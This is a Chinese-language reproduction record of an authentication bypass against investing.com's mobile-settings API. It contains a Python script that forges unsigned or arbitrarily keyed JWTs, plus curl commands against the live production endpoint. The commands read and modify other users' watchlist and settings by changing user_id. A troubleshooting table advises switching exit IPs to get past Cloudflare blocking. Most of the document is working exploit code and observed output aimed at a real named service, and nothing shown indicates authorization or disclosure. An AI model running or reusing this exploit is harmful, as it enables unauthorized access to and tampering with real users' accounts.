# investing.com endpoints mobile-settings JWT 不验签 → 伪造 user_id 越权（复现记录）

## 0. 前置条件

- 目标：`https://endpoints.investing.com`（同族网关 `endpoints.forexpros.com`）
- 无需任何账号、Cookie、Token；仅需 443 可达
- 本机有全局代理 / TUN 时，curl 一律加 `--noproxy '*'`；证书问题加 `-k`
- 接口清单来自未授权 Swagger：`/swagger/swagger.json`（339 路径，mobile-settings 的 tag 为 `public`）

## 1. 基线：接口要求 Authorization

```bash
curl -sk --noproxy '*' -i \
  -H 'User-Agent: Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X)' \
  -H 'Accept: application/json' \
  https://endpoints.investing.com/mobile-settings/v1/user-settings/general
```

实测：

```
HTTP/1.1 400
{"message":"..."}   # 无 Authorization 被拒
```

## 2. JWT 伪造脚本

服务端只解析不验签，两种形态都通：

- `alg=none`，签名为空
- `HS256` + 任意密钥（空串 / `secret` / `investing` / `changeme` 均可）

```python
#!/usr/bin/env python3
# forge.py <none|hs256> <user_id> [key]
import base64, hashlib, hmac, json, sys, time

def b64u(b: bytes) -> str:
    return base64.urlsafe_b64encode(b).rstrip(b'=').decode()

mode = sys.argv[1] if len(sys.argv) > 1 else 'none'
uid = int(sys.argv[2]) if len(sys.argv) > 2 else 1
key = sys.argv[3] if len(sys.argv) > 3 else 'secret'

if mode == 'none':
    header = {"alg": "none", "typ": "JWT"}
else:
    header = {"alg": "HS256", "typ": "JWT"}

payload = {
    "user_id": uid,
    "udid": "x",
    "exp": 9999999999,
    "DeviceToken": "x",
}

signing_input = b64u(json.dumps(header, separators=(',', ':')).encode()) + "." + \
                b64u(json.dumps(payload, separators=(',', ':')).encode())

if mode == 'none':
    token = signing_input + "."
else:
    sig = hmac.new(key.encode(), signing_input.encode(), hashlib.sha256).digest()
    token = signing_input + "." + b64u(sig)

print(token)
```

实测使用的 `alg=none` token 形态：

```
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VyX2lkIjoxLCJ1ZGlkIjoieCIsImV4cCI6OTk5OTk5OTk5OSwiRGV2aWNlVG9rZW4iOiJ4In0.
```

## 3. 验证鉴权被绕过

```bash
TOKEN=$(python forge.py none 1)
curl -sk --noproxy '*' -i \
  -H "Authorization: Bearer $TOKEN" \
  -H 'Accept: application/json' \
  https://endpoints.investing.com/mobile-settings/v1/user-settings/general
```

实测：

```
HTTP/1.1 200
{}
```

HS256 版本同样 200（任意密钥均可）：

```bash
for k in "" secret investing changeme; do
  TOKEN=$(python forge.py hs256 1 "$k")
  curl -sk --noproxy '*' -o /dev/null -w "key=$k -> %{http_code}\n" \
    -H "Authorization: Bearer $TOKEN" -H 'Accept: application/json' \
    https://endpoints.investing.com/mobile-settings/v1/user-settings/general
done
# 实测：全部 200
```

## 4. IDOR：换成任意 user_id 读他人设置

```bash
TOKEN=$(python forge.py none <VICTIM_USER_ID>)
curl -sk --noproxy '*' -i \
  -H "Authorization: Bearer $TOKEN" \
  -H 'x-os: ios' \
  -H 'Accept: application/json' \
  https://endpoints.investing.com/mobile-settings/v1/watchlist-view
```

实测：`HTTP/1.1 200`，返回该 `user_id` 的 watchlist 视图设置（该用户无设置时返回默认文档）。写接口同理，可修改他人设置。

## 5. 负控：证明缺陷仅在本服务

```bash
# 用同一个 alg=none 伪造 token 打 users 微服务
curl -sk --noproxy '*' -i \
  -H "Authorization: Bearer $TOKEN" \
  -H 'Accept: application/json' \
  'https://endpoints.investing.com/users/v1/users?ids=1'
```

实测：

```
HTTP/1.1 401
{"message":"invalid auth data"}
```

→ users 服务正确校验签名，mobile-settings 是单独缺失验签。

## 6. 判据汇总

| 观察 | 结论 |
|---|---|
| 无 Authorization → 400 | 接口存在且要求凭据 |
| 伪造 token → 200 | 鉴权被绕过 |
| 换 user_id → 返回对应数据 | 水平越权（IDOR）成立 |
| 同 token 打 users → 401 invalid auth data | 缺陷仅限 mobile-settings 服务 |

## 7. 影响边界

- 可读写任意注册用户的 mobile-settings 设置与 watchlist 视图设置
- **不含**手机号 / 邮箱等 PII（users / email 微服务鉴权正常）

## 8. 失败时的常见原因

| 现象 | 原因 / 处理 |
|---|---|
| 400（即使带 token） | Authorization 格式错误，必须是 `Bearer <token>` |
| 401 invalid auth data | 打到了验签正常的微服务（users 等），换回 `/mobile-settings/v1/*` |
| 404 或返回 HTML | 路径/Host 不对；先从 `/swagger/swagger.json` 核对路径 |
| 403 + Cloudflare 1020 | CF 规则拦截，换出口 IP 或加浏览器 UA |
| HS256 全部 401 | 目标已修复（改为验签）；`alg=none` 也被拒则确认已修复 |